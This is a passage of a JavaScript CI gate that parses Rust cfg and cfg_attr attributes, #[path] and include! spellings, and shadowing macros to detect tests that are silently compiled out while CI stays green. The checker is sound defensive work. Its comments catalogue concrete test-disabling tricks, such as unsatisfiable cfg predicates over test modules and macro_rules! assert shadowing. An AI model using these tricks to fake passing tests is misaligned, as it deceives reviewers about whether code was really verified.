  for (const m of skipCalls) {
    if (!source.startsWith(ALLOWED_BASH_SKIP, m.index)) {
      problems.push(name + ' calls t.skip() outside the ' +
        'reviewed bashOrSkip spelling');
    }
  }
  if (skipCalls.length > 0) {
    const guarded = [...code.matchAll(
      /\bassert\s*\.\s*fail\s*\(/g)].some((m) =>
      /^assert\.fail\(\s*['"]bash missing under CI/
        .test(source.slice(m.index)) &&
      /process\.env\.CI/.test(
        code.slice(Math.max(0, m.index - 160), m.index)));
    if (!guarded) {
      problems.push(name + ' uses the bashOrSkip spelling ' +
        'without the hard-fail-under-CI guard in code');
    }
  }
  return problems;
}

// Split a cfg expression's top-level comma arguments
// (whitespace already removed).
function cfgArgs(inner) {
  const args = [];
  let depth = 0;
  let start = 0;
  for (let i = 0; i < inner.length; i++) {
    if (inner[i] === '(') depth++;
    else if (inner[i] === ')') depth--;
    else if (inner[i] === ',' && depth === 0) {
      args.push(inner.slice(start, i));
      start = i + 1;
    }
  }
  args.push(inner.slice(start));
  return args.filter((a) => a !== '');
}

// Is this cfg predicate false under every configuration?
// any() with any spacing/nesting, not(all()), and
// combinations. feature = "…" is handled by the caller:
// Cargo.toml is pinned whole and declares no [features],
// so a feature cfg in this crate can never be enabled.
function cfgAlwaysFalse(expr) {
  if (expr === 'any()') return true;
  let m = /^(any|all|not)\((.*)\)$/.exec(expr);
  if (!m) return false;
  const args = cfgArgs(m[2]);
  if (m[1] === 'any') {
    return args.length > 0 && args.every(cfgAlwaysFalse);
  }
  if (m[1] === 'all') return args.some(cfgAlwaysFalse);
  return cfgAlwaysTrue(m[2]);
}

function cfgAlwaysTrue(expr) {
  if (expr === 'all()') return true;
  const m = /^(any|all|not)\((.*)\)$/.exec(expr);
  if (!m) return false;
  const args = cfgArgs(m[2]);
  if (m[1] === 'all') {
    return args.length > 0 && args.every(cfgAlwaysTrue);
  }
  if (m[1] === 'any') return args.some(cfgAlwaysTrue);
  return cfgAlwaysFalse(m[2]);
}

// Round-14 متوسط CI 8: cfg predicate/value allowlist +
// satisfiability. #[cfg(all(test, target_os = "never"))]
// over mod tests compiled out all 103 lib tests on every
// platform while cargo test stayed green: unknown
// target_os values and unknown bare predicates (never)
// were unread. Parse the cfg expression from the SOURCE
// segment (values live in string literals, blanked in
// stripped code), allow only known predicates/values,
// and evaluate over platform environments — an
// expression false in every environment (all(windows,
// unix), all(test, not(test)), target_os linux+macos)
// is compiled out unconditionally wherever it sits.
const CFG_BARE = new Set([
  'test', 'unix', 'windows', 'debug_assertions'
]);
const CFG_VALUES = {
  target_os: new Set([
    'windows', 'linux', 'macos', 'android', 'ios',
    'freebsd', 'netbsd', 'openbsd', 'dragonfly',
    'solaris', 'illumos', 'haiku', 'redox', 'fuchsia',
    'emscripten', 'wasi', 'none', 'hurd', 'espidf',
    'vxworks', 'aix', 'cygwin', 'hermit', 'uefi'
  ]),
  target_arch: new Set([
    'x86', 'x86_64', 'arm', 'aarch64', 'riscv32',
    'riscv64', 'wasm32', 'wasm64', 'powerpc',
    'powerpc64', 's390x', 'mips', 'mips64', 'loongarch64'
  ]),
  target_family: new Set(['unix', 'windows', 'wasm']),
  target_env: new Set([
    'gnu', 'msvc', 'musl', 'sgx', 'sim', 'macabi',
    'llvm', 'newlib', 'nto70', 'uclibc', 'hurd', ''
  ]),
  target_pointer_width: new Set(['16', '32', '64']),
  target_endian: new Set(['little', 'big']),
  panic: new Set(['unwind', 'abort'])
};

// Recursive-descent cfg parser over the source text.
// Returns {tree} or {error}. Tree: {op:'all'|'any'|'not',
// args} | {bare} | {key, value}.
function parseCfgExpr(text) {
  let i = 0;
  const skipWs = () => {
    while (i < text.length && /\s/.test(text[i])) i++;
  };
  function parseOne() {
    skipWs();
    const id = /^[A-Za-z_][A-Za-z0-9_]*/.exec(text.slice(i));
    if (!id) return null;
    const name = id[0];
    i += name.length;
    skipWs();
    if (text[i] === '(') {
      if (!['all', 'any', 'not'].includes(name)) return null;
      i++;
      const args = [];
      skipWs();
      if (text[i] === ')') { i++; return { op: name, args }; }
      for (;;) {
        const arg = parseOne();
        if (!arg) return null;
        args.push(arg);
        skipWs();
        if (text[i] === ',') { i++; continue; }
        if (text[i] === ')') { i++; break; }
        return null;
      }
      if (name === 'not' && args.length !== 1) return null;
      return { op: name, args };
    }
    if (text[i] === '=') {
      i++;
      skipWs();
      const str = /^"([^"]*)"/.exec(text.slice(i));
      if (!str) return null;
      i += str[0].length;
      return { key: name, value: str[1] };
    }
    return { bare: name };
  }
  const tree = parseOne();
  skipWs();
  if (!tree || i !== text.length) return { error: text };
  return { tree };
}

function cfgTreeProblems(name, tree) {
  const problems = [];
  const walk = (node) => {
    if (node.op) { node.args.forEach(walk); return; }
    if (node.bare !== undefined) {
      if (!CFG_BARE.has(node.bare)) {
        problems.push(name + ' contains #[cfg(' + node.bare +
          ')] — unknown cfg predicate; in test position ' +
          'it compiles the tests out on every platform');
      }
      return;
    }
    if (node.key === 'feature') return; // banned by name below
    const allowed = CFG_VALUES[node.key];
    if (!allowed) {
      problems.push(name + ' contains #[cfg(' + node.key +
        ' = …)] — unreviewed cfg key; review it in this ' +
        'gate before it gates code or tests');
    } else if (!allowed.has(node.value)) {
      problems.push(name + ' contains #[cfg(' + node.key +
        ' = "' + node.value + '")] — unknown ' + node.key +
        ' value; in test position it compiles the tests ' +
        'out on every platform');
    }
  };
  walk(tree);
  return problems;
}

// Evaluate a cfg tree in one environment. Every
// allowlisted key is modelled, panic / pointer width /
// endian included (round-15 متوسط CI 5: they were
// unmodelled, so all(test, panic = "abort") read as
// satisfiable). Unknown bare predicates evaluate false
// and unknown keys fail closed here; both are already
// named by cfgTreeProblems.
function cfgEval(tree, env) {
  if (tree.op === 'all') {
    return tree.args.every((a) => cfgEval(a, env));
  }
  if (tree.op === 'any') {
    return tree.args.some((a) => cfgEval(a, env));
  }
  if (tree.op === 'not') return !cfgEval(tree.args[0], env);
  if (tree.bare !== undefined) {
    if (tree.bare === 'test') return env.testFlag;
    if (tree.bare === 'unix') return env.unix;
    if (tree.bare === 'windows') return env.os === 'windows';
    if (tree.bare === 'debug_assertions') return env.debug;
    return false;
  }
  if (tree.key === 'target_os') return env.os === tree.value;
  if (tree.key === 'target_arch') return env.arch === tree.value;
  if (tree.key === 'target_env') return env.env === tree.value;
  if (tree.key === 'target_family') {
    if (tree.value === 'unix') return env.unix;
    if (tree.value === 'windows') return env.os === 'windows';
    return false;
  }
  if (tree.key === 'target_pointer_width') {
    return env.pointerWidth === tree.value;
  }
  if (tree.key === 'target_endian') {
    return env.endian === tree.value;
  }
  if (tree.key === 'panic') return env.panic === tree.value;
  return false;
}

function cfgContainsTest(tree) {
  if (tree.op) return tree.args.some(cfgContainsTest);
  return tree.bare === 'test';
}

// False under every modelled environment? Environments:
// os × arch × env × test × debug × panic × pointer ×
// endian. Keys outside the model (feature/vendor/abi)
// make the expression satisfiable for this general
// check (feature is banned separately; unknown keys
// are named by the allowlist). This general check is
// for production cfg, where android/freebsd/musl/
// panic-abort code is legitimate even though CI never
// compiles it.
function cfgUnsatisfiable(tree) {
  let modelled = true;
  const mentioned = new Set();
  const check = (node) => {
    if (node.op) { node.args.forEach(check); return; }
    if (node.bare !== undefined) mentioned.add(node.bare);
    if (node.key) {
      mentioned.add(node.key);
      if (!['target_os', 'target_arch', 'target_family',
        'target_env', 'target_pointer_width',
        'target_endian', 'panic'].includes(node.key)) {
        modelled = false;
      }
    }
  };
  check(tree);
  if (!modelled) return false;
  // Only dimensions the tree mentions vary; the rest
  // are fixed, which keeps the grid tiny (cfg(unix)
  // tries seven operating systems, not ten thousand
  // combinations).
  const osList = (mentioned.has('target_os') ||
      mentioned.has('target_family') ||
      mentioned.has('unix') || mentioned.has('windows'))
    ? [['windows', false], ['linux', true],
       ['macos', true], ['android', true], ['ios', true],
       ['freebsd', true], ['none', false]]
    : [['windows', false]];
  const archList = mentioned.has('target_arch')
    ? ['x86_64', 'aarch64', 'arm', 'x86'] : ['x86_64'];
  const envList = mentioned.has('target_env')
    ? ['gnu', 'msvc', 'musl', ''] : ['gnu'];
  const testList = mentioned.has('test')
    ? [true, false] : [true];
  const debugList = mentioned.has('debug_assertions')
    ? [true, false] : [true];
  const panicList = mentioned.has('panic')
    ? ['unwind', 'abort'] : ['unwind'];
  const pointerList = mentioned.has('target_pointer_width')
    ? ['16', '32', '64'] : ['64'];
  const endianList = mentioned.has('target_endian')
    ? ['little', 'big'] : ['little'];
  for (const [os, unix] of osList) {
    for (const arch of archList) {
      for (const envName of envList) {
        for (const testFlag of testList) {
          for (const debug of debugList) {
            for (const panic of panicList) {
              for (const pointerWidth of pointerList) {
                for (const endian of endianList) {
                  if (cfgEval(tree, {
                    os, unix, arch, env: envName,
                    testFlag, debug, panic,
                    pointerWidth, endian
                  })) return false;
                }
              }
            }
          }
        }
      }
    }
  }
  return true;
}

// Round-15 متوسط CI 5: the general model above is the
// wrong yardstick for a cfg that carries `test` or sits
// in test position (over mod tests / a #[test], or
// inside mod tests): all(test, target_os = "android")
// and not(debug_assertions) over mod tests are
// satisfiable somewhere in the general model yet false
// on every CI runner, so the tests compile out on all
// three platforms while cargo test stays green and the
// textual #[test] floors still count them. Such a cfg
// must be true in at least one ACTUAL CI environment:
// windows/x86_64/msvc, macos/aarch64, linux/x86_64/gnu
// — all panic=unwind, 64-bit, little-endian — with
// cargo test's test=true, debug_assertions=true.
// A cfg that merely carries `test` elsewhere (a helper
// compiled for tests or production, cfg(not(test))
// production code) is judged over the same three
// platforms with the (test, debug) combinations CI
// really builds: (true, true) cargo test, (false,
// true) debug build, (false, false) release build —
// so not(test) and any(windows, test) pass while
// all(test, android/musl/abort/32-bit/big-endian) and
// all(test, not(debug_assertions)) fail.
const CI_PLATFORMS = [
  { os: 'windows', unix: false, arch: 'x86_64',
    env: 'msvc' },
  { os: 'macos', unix: true, arch: 'aarch64', env: '' },
  { os: 'linux', unix: true, arch: 'x86_64', env: 'gnu' }
];
const CI_FIXED = {
  panic: 'unwind', pointerWidth: '64', endian: 'little'
};
function cfgCiTestSatisfiable(tree) {
  return CI_PLATFORMS.some((platform) => cfgEval(tree, {
    ...platform, ...CI_FIXED,
    testFlag: true, debug: true
  }));
}
function cfgCiSatisfiable(tree) {
  return CI_PLATFORMS.some((platform) =>
    [[true, true], [false, true], [false, false]]
      .some(([testFlag, debug]) => cfgEval(tree, {
        ...platform, ...CI_FIXED, testFlag, debug
      })));
}

// Round-20 متوسط (Rust): the floored file can be reached
// by spellings the round-18 path read missed —
// #[cfg_attr(all(), path = "cache.rs")] (path inside
// cfg_attr, not a bare attribute), an escaped path
// ("cache\u{2e}rs", "cach\x65.rs" — the old \c -> c
// unescape left the basename unmatched), a nested
// cfg_attr(all(), cfg_attr(…, cfg(…)/test)) whose inner
// gate was never unfolded, and include!("cache.rs")
// inside a cfg'd-out module (the included file IS the
// floored file, but no #[test] text sits in the gated
// body for containment to see). The helpers below read
// those spellings; include! of a non-.rs or floor-0 /
// unlisted file keeps its documented judgement.
function decodeRustStringEscapes(body) {
  let out = '';
  for (let i = 0; i < body.length; i++) {
    const c = body[i];
    if (c !== '\\') { out += c; continue; }
    const next = body[i + 1];
    if (next === undefined) { out += '\\'; break; }
    i++;
    if (next === 'n') out += '\n';
    else if (next === 'r') out += '\r';
    else if (next === 't') out += '\t';
    else if (next === '0') out += '\0';
    else if (next === 'x') {
      const hex = body.slice(i + 1, i + 3);
      if (/^[0-9a-fA-F]{2}$/.test(hex)) {
        out += String.fromCharCode(parseInt(hex, 16));
        i += 2;
      } else out += 'x';
    } else if (next === 'u' && body[i + 1] === '{') {
      const close = body.indexOf('}', i + 2);
      const hex = close === -1 ? ''
        : body.slice(i + 2, close).replace(/_/g, '');
      if (/^[0-9a-fA-F]{1,6}$/.test(hex) &&
          parseInt(hex, 16) <= 0x10FFFF) {
        out += String.fromCodePoint(parseInt(hex, 16));
        i = close;
      } else out += 'u';
    } else if (next === '\n' || next === '\r') {
      // Line continuation: the newline and the next
      // line's leading whitespace are not part of the
      // string value.
      while (i + 1 < body.length && /\s/.test(body[i + 1])) i++;
    } else {
      out += next; // \\ \" \' and kin
    }
  }
  return out;
}

// The value of a Rust string literal (raw or escaped),
// or null when the text is not exactly one literal.
function rustStringLiteralValue(text) {
  const t = text.trim();
  let m = /^r(#+)"([\s\S]*)"\1$/.exec(t);
  if (m) return m[2];
  m = /^r"([^"]*)"$/.exec(t);
  if (m) return m[1];
  m = /^"((?:\\[\s\S]|[^"\\])*)"$/.exec(t);
  if (m) return decodeRustStringEscapes(m[1]);
  return null;
}

// Top-level comma arguments of an attribute body,
// string-aware (escaped and raw strings, so a comma or
// bracket inside a path/cfg value cannot split an arg).
function splitRustAttrArgs(inner) {
  const args = [];
  let depth = 0;
  let start = 0;
  for (let i = 0; i < inner.length; i++) {
    const c = inner[i];
    if (c === '"') {
      i++;
      while (i < inner.length && inner[i] !== '"') {
        if (inner[i] === '\\') i++;
        i++;
      }
    } else if (c === 'r' &&
        (inner[i + 1] === '"' || inner[i + 1] === '#') &&
        !/[\w]/.test(inner[i - 1] || '')) {
      const m = /^r(#+)"/.exec(inner.slice(i)) ||
        (inner[i + 1] === '"' ? { 0: 'r"', 1: '' } : null);
      if (m) {
        const close = '"' + m[1];
        const at = inner.indexOf(close, i + m[0].length);
        i = at === -1 ? inner.length : at + close.length - 1;
      }
    } else if (c === '(' || c === '[' || c === '{') depth++;
    else if (c === ')' || c === ']' || c === '}') depth--;
    else if (c === ',' && depth === 0) {
      args.push(inner.slice(start, i));
      start = i + 1;
    }
  }
  args.push(inner.slice(start));
  return args;
}

// Every path = "…" value an attribute applies: the bare
// #[path = …] and path inside cfg_attr(…), nested
// cfg_attr included, escapes decoded.
function rustPathAttrValues(sourceBody) {
  const values = [];
  const bare = /^path\s*=\s*([\s\S]+)$/
    .exec(sourceBody.trim());
  if (bare) {
    const value = rustStringLiteralValue(bare[1]);
    if (value !== null) values.push(value);
    return values;
  }
  const cfgAttr = /^cfg_attr\s*\(([\s\S]*)\)$/
    .exec(sourceBody.trim());
  if (!cfgAttr) return values;
  for (const arg of splitRustAttrArgs(cfgAttr[1]).slice(1)) {
    values.push(...rustPathAttrValues(arg.trim()));
  }
  return values;
}

// The floored basename a path value loads (cache for
// "dir/cache.rs" with floor > 0), or null for a floor-0
// or unlisted file.
function rustFlooredBasename(value) {
  const base = value.split(/[\\/]/).pop()
    .replace(/\.rs$/, '');
  return Object.entries(RUST_TEST_FLOORS)
    .some(([file, floor]) => floor > 0 &&
      file.split('/').pop() === base + '.rs')
    ? base : null;
}

// The file an include!(…) argument loads when it is a
// literal or a concat! of literals, else null.
function rustIncludeArgValue(arg) {
  const value = rustStringLiteralValue(arg);
  if (value !== null) return value;
  const concat = /^concat\s*!\s*\(([\s\S]*)\)$/
    .exec(arg.trim());
  if (!concat) return null;
  const parts = splitRustAttrArgs(concat[1])
    .map((part) => rustStringLiteralValue(part));
  return parts.every((part) => part !== null)
    ? parts.join('') : null;
}

// An include!("<floored>.rs") anywhere in a code span
// (the string is blanked in stripped code, read back
// from the source span at the same offsets).
function rustIncludeFlooredFile(codeText, sourceText) {
  for (const m of codeText.matchAll(
      /\b(?:[A-Za-z_][A-Za-z0-9_]*::)*include\s*!\s*\(/g)) {
    const open = m.index + m[0].length - 1;
    const close = balancedEnd(codeText, open);
    const value = rustIncludeArgValue(
      sourceText.slice(open + 1, close));
    if (value !== null &&
        rustFlooredBasename(value) !== null) {
      return value;
    }
  }
  return null;
}

// The same, only for an include! at the head of the
// span (the gated item itself is the include).
function rustHeadIncludeFlooredFile(codeText, sourceText) {
  const m = /^\s*(?:[A-Za-z_][A-Za-z0-9_]*::)*include\s*!\s*\(/
    .exec(codeText);
  if (!m) return null;
  const open = m[0].length - 1;
  const close = balancedEnd(codeText, open);
  const value = rustIncludeArgValue(
    sourceText.slice(open + 1, close));
  return value !== null &&
    rustFlooredBasename(value) !== null ? value : null;
}

function rustDisableProblems(name, source) {
  const problems = [];
  const code = stripRustNonCode(source);
  if (/#\[\s*ignore\b/.test(code)) {
    problems.push(name + ' contains #[ignore] — a disabled ' +
      'Rust test still reports green');
  }
  if (/#\[\s*cfg_attr\([^\]]*\bignore\b/.test(code)) {
    problems.push(name + ' contains cfg_attr(…, ignore)');
  }
  // Round-20 متوسط: a macro shadowing assert!/assert_eq!/
  // assert_ne! makes every such assertion in scope
  // assert nothing while the tests still report green
  // (mod tests { macro_rules! assert { … } #[test] fn x()
  // { assert!(false); } } passed). No reviewed Rust file
  // defines one — the shipped macro is log_line, which
  // stays clean; prose naming the spelling is blanked.
  // Round-21 بسيط: panic!/unreachable!/todo!/
  // unimplemented! shadowed the same way hollow out
  // every explicit failure point in scope.
  for (const m of code.matchAll(
      /\bmacro_rules\s*!\s*(?:r#)?(assert_eq|assert_ne|assert|panic|unreachable|todo|unimplemented)\b/g)) {
    problems.push(name + ' contains macro_rules! ' + m[1] +
      ' — a macro shadowing ' + m[1] + '! neutralizes ' +
      'every such assertion/failure point in scope');
  }
  // Every attribute, balanced-bracket extracted from
  // stripped code (strings/comments blanked, so a cfg
  // mentioned in prose cannot flag, and spacing inside
  // the attribute cannot hide it).
  const attrs = [];
  for (const m of code.matchAll(/#(!)?\[/g)) {
    let depth = 0;
    let end = -1;
    for (let i = m.index + 1; i < code.length; i++) {
      if (code[i] === '[') depth++;
      else if (code[i] === ']') {
        depth--;
        if (depth === 0) { end = i; break; }
      }
    }
    if (end === -1) break;
    const bodyAt = m.index + m[0].length;
    attrs.push({
      index: m.index,
      end: end + 1,
      // Round-16: inner attributes (#![cfg(…)]) gate the
      // whole file, tests included, so they are read too.
      inner: Boolean(m[1]),
      body: code.slice(bodyAt, end).trim(),
      // Same span in the source: cfg values are string
      // literals, blanked in stripped code.
      sourceBody: source.slice(bodyAt, end).trim()
    });
  }
  // Round-15 متوسط CI 5: which attributes sit in test
  // position — inside a mod tests block, in an attribute
  // group carrying #[test] (or cfg_attr gating test), or
  // over the mod tests item itself. A cfg there is
  // judged against cargo test on the CI platforms, not
  // the general environment model.
  // Round-16 متوسط CI 1: test position is containment,
  // not the name `tests` — renaming the module
  // (#[cfg(target_os = "android")] mod checks { #[test]
  // … }), wrapping it (#[cfg(…)] mod inner { #[cfg(test)]
  // mod tests { … } }), or gating any item whose
  // balanced body holds a #[test]/mod tests compiled the
  // file's tests out on every CI platform while the
  // textual #[test] floors still counted them. Any
  // cfg/cfg_attr over such an item — and an inner
  // #![cfg(…)] over a file holding tests — is judged by
  // cfgCiTestSatisfiable. Real platform cfg over a test
  // module (cfg(windows), cfg(unix), cfg(not(windows)),
  // cfg(test)) stays accepted exactly as before, and a
  // cfg over a module/item holding no tests keeps the
  // general model (android production code included).
  // Round-20 متوسط: containment also reads an
  // include!("<floored>.rs") in the gated body — the
  // included file is the floored file itself, so
  // #[cfg(not(test))] mod cache { include!("cache.rs"); }
  // compiled its tests out with no #[test] text in the
  // body. A non-.rs include and a floor-0/unlisted .rs
  // keep the general model (documented bound).
  const containsTests = (text, sourceText) =>
    /#\[\s*(?:[A-Za-z_][A-Za-z0-9_]*::)*test\s*\]/.test(text) ||
    /#\[\s*cfg_attr\([^\]]*\btest\b/.test(text) ||
    /\bmod\s+tests\b/.test(text) ||
    rustIncludeFlooredFile(text, sourceText || text) !== null;
  const modTestsRanges = [];
  for (const m of code.matchAll(/\bmod\s+tests\s*\{/g)) {
    const open = m.index + m[0].length - 1;
    modTestsRanges.push([open, balancedEnd(code, open)]);
  }
  const attrGroups = [];
  for (const attr of attrs) {
    const prev = attrGroups[attrGroups.length - 1];
    if (prev && !attr.inner && /^\s*$/.test(
        code.slice(prev[prev.length - 1].end, attr.index))) {
      prev.push(attr);
    } else {
      attrGroups.push([attr]);
    }
  }
  for (const group of attrGroups) {
    const groupEnd = group[group.length - 1].end;
    const after = code.slice(groupEnd);
    const itemIsModTests =
      /^\s*(?:pub\s*(?:\([^)]*\)\s*)?)?mod\s+tests\b/
        .test(after);
    // The gated item's balanced body, when it has one: a
    // mod <any name> { … } by name, and any other item
    // (fn/impl/const …) up to its first top-level brace.
    // A semicolon first means a bodyless item (mod x;,
    // fn x();, use …;) — nothing is contained here.
    let itemContainsTests = false;
    const modItem = /^\s*(?:pub\s*(?:\([^)]*\)\s*)?)?mod\s+[A-Za-z_][A-Za-z0-9_]*\s*\{/
      .exec(after);
    // Round-17 بسيط CI: an external mod <name>; whose
    // <name>.rs sits in RUST_TEST_FLOORS with tests is
    // test position too — #[cfg(not(test))] mod cache;
    // compiled the file's tests out while the textual
    // floor still counted them. A floor-0 or unlisted
    // module (mod main;, mod prod;) keeps the general
    // model, and a CI-satisfiable cfg (cfg(windows) mod
    // cache;) passes the test-position judgement below.
    // Round-18 بسيط 3: the declared name is not the file
    // — #[path = "cache.rs"] mod c; loads cache.rs under
    // another name, and mod r#cache; is cache spelled
    // raw; both passed while compiling the floored
    // file's tests out. Resolve a #[path] in the group
    // (sourceBody: the string is blanked in stripped
    // code) and judge the floor by its basename without
    // .rs instead of the declared name; accept an
    // optional r# before the name. A path to a floor-0
    // or unlisted file keeps the general model, as does
    // the plain declaration with no cfg at all.
    // Round-20 متوسط: path inside cfg_attr(…) (nested
    // included) is read too, and Rust escapes in the
    // path value are decoded before the basename —
    // #[cfg_attr(all(), path = "cache.rs")] and
    // #[path = "cache\u{2e}rs"] / "cach\x65.rs" both
    // loaded the floored file while reading as an
    // unlisted name.
    const externalMod = /^\s*(?:pub\s*(?:\([^)]*\)\s*)?)?mod\s+(?:r#)?([A-Za-z_][A-Za-z0-9_]*)\s*;/
      .exec(after);
    if (externalMod) {
      const pathNames = [];
      for (const a of group) {
        for (const value of rustPathAttrValues(a.sourceBody)) {
          pathNames.push(value.split(/[\\/]/).pop()
            .replace(/\.rs$/, ''));
        }
      }
      const effectiveNames = pathNames.length
        ? pathNames : [externalMod[1]];
      if (effectiveNames.some((effective) =>
          Object.entries(RUST_TEST_FLOORS)
            .some(([file, floor]) => floor > 0 &&
              file.split('/').pop() === effective + '.rs'))) {
        itemContainsTests = true;
      }
    }
    // Round-20 متوسط: the gated item can BE the include
    // (#[cfg(not(test))] include!("cache.rs");) — test
    // position judged by the same disable criterion.
    if (rustHeadIncludeFlooredFile(
        after, source.slice(groupEnd)) !== null) {
      itemContainsTests = true;
    }
    if (modItem) {
      const open = groupEnd + modItem[0].length - 1;
      const close = balancedEnd(code, open) + 1;
      itemContainsTests = itemContainsTests ||
        containsTests(code.slice(open, close),
          source.slice(open, close));
    } else if (!itemContainsTests) {
      let depth = 0;
      for (let i = 0; i < after.length; i++) {
        const c = after[i];
        if (c === '(' || c === '[') depth++;
        else if (c === ')' || c === ']') depth--;
        else if (depth === 0 && c === ';') break;
        else if (depth === 0 && c === '{') {
          const close = balancedEnd(after, i) + 1;
          itemContainsTests = containsTests(
            after.slice(i, close),
            source.slice(groupEnd + i, groupEnd + close));
          break;
        }
      }
    }
    const groupHasTest = group.some((a) =>
      /^(?:[A-Za-z_][A-Za-z0-9_]*::)*test$/.test(a.body) ||
      (/^cfg_attr\s*\(/.test(a.body) &&
       /\btest\b/.test(a.body)));
    for (const attr of group) {
      attr.testPosition = itemIsModTests || groupHasTest ||
        itemContainsTests ||
        (attr.inner && containsTests(code, source)) ||
        modTestsRanges.some(([a, b]) =>
          attr.index > a && attr.index < b);
    }
  }
  for (const { body, sourceBody, testPosition } of attrs) {
    const cfg = /^cfg\s*\(([\s\S]*)\)$/.exec(body);
    if (cfg) {
      const expr = cfg[1].replace(/\s+/g, '');
      if (cfgAlwaysFalse(expr)) {
        problems.push(name + ' contains #[cfg(' + expr +
          ')] — code compiled out unconditionally');
      }
      if (/\bfeature\s*=/.test(cfg[1])) {
        problems.push(name + ' contains #[cfg(feature = …)]' +
          ' — Cargo.toml declares no [features], so the ' +
          'gated code (a #[test] included) can never ' +
          'compile in; review the feature in this gate');
      }
      // Round-14 متوسط CI 8: allowlist + satisfiability
      // over the source expression (values included).
      const srcCfg = /^cfg\s*\(([\s\S]*)\)$/.exec(sourceBody);
      const parsed = srcCfg ? parseCfgExpr(srcCfg[1])
        : { error: sourceBody };
      if (parsed.error) {
        problems.push(name + ' contains an unparseable ' +
          '#[cfg(…)] expression ' +
          JSON.stringify(sourceBody) + ' — a cfg this ' +
          'gate cannot read is a cfg it cannot vouch for');
      } else {
        problems.push(...cfgTreeProblems(name, parsed.tree));
        if (cfgUnsatisfiable(parsed.tree)) {
          problems.push(name + ' contains #[cfg(' +
            srcCfg[1].replace(/\s+/g, ' ') + ')] — false ' +
            'under every platform environment, so the ' +
            'gated code (a test module included) is ' +
            'compiled out unconditionally');
        }
        if (testPosition &&
            !cfgCiTestSatisfiable(parsed.tree)) {
          problems.push(name + ' contains #[cfg(' +
            srcCfg[1].replace(/\s+/g, ' ') + ')] in test ' +
            'position — false under cargo test on every ' +
            'CI platform (windows/x86_64/msvc, ' +
            'macos/aarch64, linux/x86_64/gnu, test and ' +
            'debug_assertions on, panic=unwind, 64-bit, ' +
            'little-endian), so the tests compile out ' +
            'everywhere CI runs');
        } else if (cfgContainsTest(parsed.tree) &&
            !cfgCiSatisfiable(parsed.tree)) {
          problems.push(name + ' contains #[cfg(' +
            srcCfg[1].replace(/\s+/g, ' ') + ')] carrying ' +
            'test — false in every actual CI environment, ' +
            'so the gated code never compiles in CI');
        }
      }
    }
    // cfg_attr condition: same allowlist/satisfiability
    // when it gates test/ignore, unknown predicates
    // anywhere (cfg_attr(never, allow) is unreviewed).
    // Round-16: in test position (containment, above)
    // the condition itself is judged by
    // cfgCiTestSatisfiable like a plain cfg, and an
    // applied cfg(…) attribute is unfolded — the
    // effective gate is all(condition, inner cfg), so
    // cfg_attr(all(), cfg(target_os = "android")) over a
    // test module is the android cfg it spells.
    // Round-20 متوسط: the unfolding is recursive — a
    // nested cfg_attr(all(), cfg_attr(all(),
    // cfg(target_os = "android"))) over mod tests, the
    // cfg(not(test)) spelling over mod cache;, and
    // cfg_attr(all(), cfg_attr(target_os = "android",
    // test)) on a function all compiled the tests out
    // while only the outer condition was judged. Each
    // level is judged on the accumulated effective
    // condition all(outer…, this), and an applied
    // cfg(…) on all(conditions…, inner).
    const cfgAttr = /^cfg_attr\s*\(([\s\S]*)\)$/
      .exec(sourceBody);
    if (cfgAttr) {
      const judgeCfgAttr = (innerText, inherited, label) => {
        const args = splitRustAttrArgs(innerText);
        const cond = args[0] || '';
        const appliedArgs = args.slice(1);
        const parsed = parseCfgExpr(cond);
        if (parsed.error) {
          problems.push(name + ' contains an unparseable ' +
            'cfg_attr condition ' + JSON.stringify(cond));
          return;
        }
        problems.push(...cfgTreeProblems(name, parsed.tree));
        const condTrees = [...inherited, parsed.tree];
        const effectiveCond = condTrees.length === 1
          ? condTrees[0] : { op: 'all', args: condTrees };
        const condLabel = label + cond.replace(/\s+/g, ' ');
        const directTestOrIgnore = appliedArgs.some((arg) =>
          /^(?:[A-Za-z_][A-Za-z0-9_]*::)*(?:test|ignore)$/
            .test(arg.trim()));
        const directTest = appliedArgs.some((arg) =>
          /^(?:[A-Za-z_][A-Za-z0-9_]*::)*test$/
            .test(arg.trim()));
        if (cfgUnsatisfiable(effectiveCond) &&
            directTestOrIgnore) {
          problems.push(name + ' contains cfg_attr(' +
            condLabel + ', test/ignore) ' +
            '— a test compiled out by cfg');
        }
        if (testPosition &&
            !cfgCiTestSatisfiable(effectiveCond)) {
          problems.push(name + ' contains cfg_attr(' +
            condLabel + ', …) in test ' +
            'position — the condition is false under ' +
            'cargo test on every CI platform, so the ' +
            'tests it gates compile out everywhere CI runs');
        } else if (directTest &&
            !cfgCiTestSatisfiable(effectiveCond)) {
          problems.push(name + ' contains cfg_attr(' +
            condLabel + ', test) — the ' +
            'condition is false under cargo test on ' +
            'every CI platform, so the function is never ' +
            'a test in CI');
        } else if (cfgContainsTest(effectiveCond) &&
            !cfgCiSatisfiable(effectiveCond)) {
          problems.push(name + ' contains cfg_attr(' +
            condLabel + ', …) carrying ' +
            'test — false in every actual CI environment');
        }
        for (const arg of appliedArgs) {
          const nested = /^cfg_attr\s*\(([\s\S]*)\)$/
            .exec(arg.trim());
          if (nested) {
            judgeCfgAttr(nested[1], condTrees,
              condLabel + ', cfg_attr(');
            continue;
          }
          // Applied cfg(…) attributes, unfolded: judge
          // the effective all(conditions…, inner) gate.
          const inner = /^\s*cfg\s*\(([\s\S]*)\)\s*$/
            .exec(arg);
          if (!inner) continue;
          const innerParsed = parseCfgExpr(inner[1]);
          if (innerParsed.error) {
            problems.push(name + ' contains an ' +
              'unparseable cfg_attr applied cfg ' +
              JSON.stringify(arg.trim()));
            continue;
          }
          problems.push(
            ...cfgTreeProblems(name, innerParsed.tree));
          const effective = {
            op: 'all',
            args: [...condTrees, innerParsed.tree]
          };
          if (/\bfeature\s*=/.test(inner[1])) {
            problems.push(name + ' contains cfg_attr(…, ' +
              'cfg(feature = …)) — Cargo.toml declares ' +
              'no [features], so the gated code can ' +
              'never compile in');
          }
          if (cfgUnsatisfiable(effective)) {
            problems.push(name + ' contains cfg_attr(' +
              condLabel + ', cfg(' +
              inner[1].replace(/\s+/g, ' ') + ')) — the ' +
              'effective cfg is false under every ' +
              'platform environment');
          }
          if (testPosition &&
              !cfgCiTestSatisfiable(effective)) {
            problems.push(name + ' contains cfg_attr(' +
              condLabel + ', cfg(' +
              inner[1].replace(/\s+/g, ' ') + ')) in test ' +
              'position — the effective cfg is false ' +
              'under cargo test on every CI platform, ' +
              'so the tests compile out everywhere CI runs');
          } else if (cfgContainsTest(effective) &&
              !cfgCiSatisfiable(effective)) {
            problems.push(name + ' contains cfg_attr(' +
              condLabel + ', cfg(' +
